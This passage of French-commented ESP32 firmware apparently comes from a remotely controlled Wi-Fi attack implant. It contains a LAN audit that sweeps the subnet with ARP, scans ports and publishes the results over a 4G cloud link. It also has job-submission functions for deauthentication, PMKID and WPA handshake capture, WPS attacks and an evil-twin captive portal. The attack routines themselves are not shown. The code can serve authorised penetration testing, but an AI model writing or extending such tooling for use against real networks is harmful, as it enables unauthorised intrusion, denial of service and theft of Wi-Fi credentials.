            if ((s_lan_hosts[i].ports & (1u << p)) != 0) {
                open++;
            }
        }
    }
    const char *const iso = lan_isolation(prefix, gw_seen, peers);

    cJSON *o = cJSON_CreateObject();
    if (o == NULL) {
        ESP_LOGE(TAG, "lan : résumé JSON impossible à allouer");
        return;
    }
    cJSON_AddStringToObject(o, "cmd", "lan");
    cJSON_AddBoolToObject(o, "ok", true);
    cJSON_AddStringToObject(o, "ssid", a->ssid);
    cJSON_AddStringToObject(o, "ip", s_ip);
    cJSON_AddStringToObject(o, "mask", s_mask);
    cJSON_AddNumberToObject(o, "prefix", prefix);
    cJSON_AddStringToObject(o, "gw", s_gw);
    cJSON *dns = cJSON_AddArrayToObject(o, "dns");
    if (dns != NULL) {
        if (dns1[0] != '\0') {
            cJSON_AddItemToArray(dns, cJSON_CreateString(dns1));
        }
        if (dns2[0] != '\0') {
            cJSON_AddItemToArray(dns, cJSON_CreateString(dns2));
        }
    }
    cJSON_AddBoolToObject(o, "gw_seen", gw_seen);
    cJSON_AddStringToObject(o, "isolation", iso);
    cJSON_AddNumberToObject(o, "scanned", s_lan_scanned);
    cJSON_AddNumberToObject(o, "found", (uint32_t)s_lan_n);
    cJSON_AddNumberToObject(o, "open", (uint32_t)open);
    cJSON *hosts = cJSON_AddArrayToObject(o, "hosts");
    for (size_t i = 0; hosts != NULL && i < s_lan_n; i++) {
        char h_ip[18];
        char h_mac[18];
        ip_str(h_ip, sizeof h_ip, s_lan_hosts[i].ip);
        mac_str(h_mac, s_lan_hosts[i].mac);
        cJSON *h = cJSON_CreateObject();
        if (h == NULL) {
            break;
        }
        cJSON_AddStringToObject(h, "ip", h_ip);
        cJSON_AddStringToObject(h, "mac", h_mac);
        cJSON_AddBoolToObject(h, "gw", s_lan_hosts[i].gw);
        cJSON *ports = cJSON_AddArrayToObject(h, "ports");
        for (uint8_t p = 0; p < LAN_PORT_COUNT; p++) {
            if ((s_lan_hosts[i].ports & (1u << p)) != 0) {
                cJSON_AddItemToArray(ports, cJSON_CreateNumber(s_lan_ports[p]));
            }
        }
        cJSON_AddItemToArray(hosts, h);
    }

    char *const body = cJSON_PrintUnformatted(o);
    cJSON_Delete(o);
    if (body == NULL) {
        ESP_LOGE(TAG, "lan : résumé JSON impossible à formater");
        return;
    }
    const esp_err_t pub = cloud_publish_ack_json(body);
    cJSON_free(body);
    if (pub != ESP_OK) {
        ESP_LOGW(TAG, "lan : publication du résumé impossible (%s)", esp_err_to_name(pub));
    }
    ESP_LOGW(TAG, "lan : %u hôte(s), %u port(s) ouvert(s), isolation %s",
             (unsigned)s_lan_n, (unsigned)open, iso);
}

// Audit du LAN après le bail DHCP. La 4G reste la route par défaut : les sondes sortent par
// WIFI_STA_DEF parce qu'elles sont liées à l'IP source du bail, jamais par PPP.
static esp_err_t lan_audit(const struct lan_arg *a)
{
    esp_netif_t *const sta = esp_netif_get_handle_from_ifkey("WIFI_STA_DEF");
    esp_netif_ip_info_t info;
    if (sta == NULL || esp_netif_get_ip_info(sta, &info) != ESP_OK) {
        ESP_LOGE(TAG, "lan : informations IP du netif STA indisponibles");
        return ESP_ERR_INVALID_STATE;
    }
    esp_netif_t *const ppp = esp_netif_get_handle_from_ifkey("PPP_DEF");
    if (ppp != NULL) {
        esp_netif_set_default_netif(ppp);            // la 4G garde la main : MQTT continue (F15-T5)
    }
    struct netif *const nif = (struct netif *)esp_netif_get_netif_impl(sta);
    if (nif == NULL) {
        ESP_LOGE(TAG, "lan : interface lwIP du netif STA indisponible");
        return ESP_ERR_INVALID_STATE;
    }

    const uint32_t self = ntohl(info.ip.addr);
    const uint32_t gw = ntohl(info.gw.addr);
    const uint32_t mask = ntohl(info.netmask.addr);
    const uint8_t prefix = mask_prefix(mask);
    // Sous-réseau balayé : celui du bail, plafonné à /24 (254 adresses au plus).
    const uint32_t scan_mask = (prefix < LAN_PREFIX_MIN) ? 0xFFFFFF00u : mask;
    const uint32_t net = self & scan_mask;

    char s_self[18];
    char s_gw[18];
    char dns1[18] = "";
    char dns2[18] = "";
    ip_str(s_self, sizeof s_self, self);
    ip_str(s_gw, sizeof s_gw, gw);
    esp_netif_dns_info_t dns;
    if (esp_netif_get_dns_info(sta, ESP_NETIF_DNS_MAIN, &dns) == ESP_OK && dns.ip.u_addr.ip4.addr != 0) {
        ip_str(dns1, sizeof dns1, ntohl(dns.ip.u_addr.ip4.addr));
    }
    if (esp_netif_get_dns_info(sta, ESP_NETIF_DNS_BACKUP, &dns) == ESP_OK && dns.ip.u_addr.ip4.addr != 0) {
        ip_str(dns2, sizeof dns2, ntohl(dns.ip.u_addr.ip4.addr));
    }

    const int64_t deadline = esp_timer_get_time() + (int64_t)a->dur_s * 1000000;
    ESP_LOGW(TAG, "lan : « %s » IP %s/%u, passerelle %s, %u s d'audit (4G = route par défaut)",
             a->ssid, s_self, (unsigned)prefix, s_gw, (unsigned)a->dur_s);

    lan_arp_sweep(nif, net, scan_mask, self, gw, deadline);
    lan_gw_first(gw);
    lan_port_scan(self, deadline);
    lan_publish(a, self, mask, gw, prefix, dns1, dns2);
    return ESP_OK;
}

static esp_err_t job_lan(void *arg)
{
    const struct lan_arg *a = arg;
    lan_reset();
    esp_err_t err = sta_up(a->ssid, a->pass, LAN_TIMEOUT_S);
    if (err != ESP_OK) {
        ESP_LOGW(TAG, "lan : pas de bail DHCP sur « %s » (%s)", a->ssid, esp_err_to_name(err));
    } else {
        err = lan_audit(a);
    }
    sta_down();
    return err;
}

/* ------------------------------ Soumissions --------------------------- */

esp_err_t job_submit_deauth(const char *bssid, const char *client, uint32_t channel, uint32_t dur_s)
{
    uint8_t mac[6];
    uint8_t cli[6];
    if (!parse_mac(bssid, mac)) {
        return ESP_ERR_INVALID_ARG;
    }
    bool have_client = (client != NULL && client[0] != '\0');
    if (have_client && !parse_mac(client, cli)) {
        return ESP_ERR_INVALID_ARG;
    }
    if (channel < WIFI_CHANNEL_MIN || channel > WIFI_CHANNEL_MAX) {
        return ESP_ERR_INVALID_ARG;
    }
    if (dur_s == 0) {
        dur_s = DEAUTH_DEFAULT_S;
    }
    if (dur_s > DEAUTH_MAX_S) {
        dur_s = DEAUTH_MAX_S;
    }
    struct deauth_arg arg = { 0 };
    memcpy(arg.bssid, mac, 6);
    arg.have_client = have_client;
    if (have_client) {
        memcpy(arg.client, cli, 6);
    }
    arg.channel = (uint8_t)channel;
    arg.dur_s = dur_s;
    const radio_job_t job = {
        .name = "deauth",
        .needs = WIFI_MODE_STA,
        .run = job_deauth,
        .arg = &arg,
        .arg_size = sizeof arg,
        .max_s = dur_s + 2,
    };
    return radio_submit(&job);
}

esp_err_t job_submit_pmkid(const char *bssid, const char *ssid, uint32_t channel, uint32_t timeout_s)
{
    uint8_t mac[6];
    if (!parse_mac(bssid, mac)) {
        return ESP_ERR_INVALID_ARG;
    }
    if (ssid == NULL || ssid[0] == '\0' || strlen(ssid) > 32) {
        return ESP_ERR_INVALID_ARG;
    }
    if (channel < WIFI_CHANNEL_MIN || channel > WIFI_CHANNEL_MAX) {
        return ESP_ERR_INVALID_ARG;
    }
    if (timeout_s == 0) {
        timeout_s = PMKID_TIMEOUT_S;
    }
    if (timeout_s > PMKID_TIMEOUT_MAX_S) {
        timeout_s = PMKID_TIMEOUT_MAX_S;
    }
    struct pmkid_arg arg = { 0 };
    memcpy(arg.bssid, mac, 6);
    strlcpy(arg.ssid, ssid, sizeof arg.ssid);
    arg.channel = (uint8_t)channel;
    arg.timeout_s = timeout_s;
    const radio_job_t job = {
        .name = "pmkid",
        .needs = WIFI_MODE_STA,
        .run = job_pmkid,
        .arg = &arg,
        .arg_size = sizeof arg,
        .max_s = timeout_s + 5,          // marge pour l'association et le nettoyage
    };
    return radio_submit(&job);
}

esp_err_t job_submit_handshake(const char *bssid, const char *ssid, uint32_t channel, uint32_t timeout_s)
{
    uint8_t mac[6];
    if (!parse_mac(bssid, mac)) {
        return ESP_ERR_INVALID_ARG;
    }
    if (ssid == NULL || ssid[0] == '\0' || strlen(ssid) > 32) {
        return ESP_ERR_INVALID_ARG;
    }
    if (channel < WIFI_CHANNEL_MIN || channel > WIFI_CHANNEL_MAX) {
        return ESP_ERR_INVALID_ARG;
    }
    if (timeout_s == 0) {
        timeout_s = HANDSHAKE_TIMEOUT_S;
    }
    if (timeout_s > HANDSHAKE_MAX_S) {
        timeout_s = HANDSHAKE_MAX_S;
    }
    struct handshake_arg arg = { 0 };
    memcpy(arg.bssid, mac, 6);
    strlcpy(arg.ssid, ssid, sizeof arg.ssid);
    arg.channel = (uint8_t)channel;
    arg.timeout_s = timeout_s;
    const radio_job_t job = {
        .name = "handshake",
        .needs = WIFI_MODE_STA,
        .run = job_handshake,
        .arg = &arg,
        .arg_size = sizeof arg,
        .max_s = timeout_s + HANDSHAKE_MARGIN_S,
    };
    return radio_submit(&job);
}

esp_err_t job_submit_wps(const char *bssid, uint32_t channel, uint32_t dur_s)
{
    uint8_t mac[6];
    if (!parse_mac(bssid, mac)) {
        return ESP_ERR_INVALID_ARG;
    }
    if (channel < WIFI_CHANNEL_MIN || channel > WIFI_CHANNEL_MAX) {
        return ESP_ERR_INVALID_ARG;
    }
    if (dur_s == 0) {
        dur_s = WPS_DEFAULT_S;
    }
    if (dur_s > WPS_MAX_S) {
        dur_s = WPS_MAX_S;
    }
    struct wps_arg arg = { 0 };
    memcpy(arg.bssid, mac, 6);
    arg.channel = (uint8_t)channel;
    arg.dur_s = dur_s;
    const radio_job_t job = {
        .name = "wps",
        .needs = WIFI_MODE_STA,
        .run = job_wps,
        .arg = &arg,
        .arg_size = sizeof arg,
        .max_s = dur_s + WPS_MARGIN_S,   // marge pour le canal et le nettoyage promiscuous
    };
    return radio_submit(&job);
}

esp_err_t job_submit_evil(const char *ssid, uint32_t dur_s)
{
    if (ssid == NULL || ssid[0] == '\0' || strlen(ssid) > 32) {
        return ESP_ERR_INVALID_ARG;
    }
    struct portal_arg arg = { 0 };
    strlcpy(arg.ssid, ssid, sizeof arg.ssid);
    const radio_job_t job = {
        .name = "evil",
        .needs = WIFI_MODE_APSTA,
        .run = job_evil,
        .arg = &arg,
        .arg_size = sizeof arg,
        .max_s = dur_s ? dur_s : MAINT_TIMEOUT_S,
    };
    return radio_submit(&job);
}

esp_err_t job_submit_pause(void)
{
    const radio_job_t job = {
        .name = "pause",
        .needs = WIFI_MODE_STA,
        .run = job_idle,
        .arg = NULL,
        .arg_size = 0,
        .max_s = 0,
    };
    return radio_submit(&job);
}

esp_err_t job_submit_sta(const char *ssid, const char *pass, uint32_t timeout_s)
{
    if (ssid == NULL || ssid[0] == '\0' || strlen(ssid) > 32) {
        return ESP_ERR_INVALID_ARG;
    }
    if (pass != NULL && strlen(pass) > 63) {
        return ESP_ERR_INVALID_ARG;
    }
    struct sta_arg arg = { 0 };
    strlcpy(arg.ssid, ssid, sizeof arg.ssid);
    if (pass != NULL) {
        strlcpy(arg.pass, pass, sizeof arg.pass);
    }
    arg.timeout_s = timeout_s ? timeout_s : STA_TIMEOUT_S;
    const radio_job_t job = {
        .name = "sta",
        .needs = WIFI_MODE_STA,          // une connexion STA n'a pas besoin du SoftAP
        .run = job_sta,
        .arg = &arg,
        .arg_size = sizeof arg,
        .max_s = arg.timeout_s + 5,
    };
    return radio_submit(&job);
}

esp_err_t job_submit_lan(const char *ssid, const char *pass, uint32_t dur_s)
{
    if (ssid == NULL || ssid[0] == '\0' || strlen(ssid) > 32) {
        return ESP_ERR_INVALID_ARG;
    }
    if (pass != NULL && strlen(pass) > 63) {
        return ESP_ERR_INVALID_ARG;
    }
    if (dur_s == 0) {
        dur_s = LAN_DUR_S;
    }
    if (dur_s > LAN_DUR_MAX_S) {
        dur_s = LAN_DUR_MAX_S;
    }
    struct lan_arg arg = { 0 };
    strlcpy(arg.ssid, ssid, sizeof arg.ssid);
    if (pass != NULL) {
        strlcpy(arg.pass, pass, sizeof arg.pass);
    }
    arg.dur_s = dur_s;
    const radio_job_t job = {
        .name = "lan",
        .needs = WIFI_MODE_STA,          // STA seule : la 4G doit rester disponible pour MQTT
        .run = job_lan,
        .arg = &arg,
        .arg_size = sizeof arg,
        .max_s = LAN_TIMEOUT_S + dur_s + LAN_MARGIN_S,
    };
    return radio_submit(&job);
}
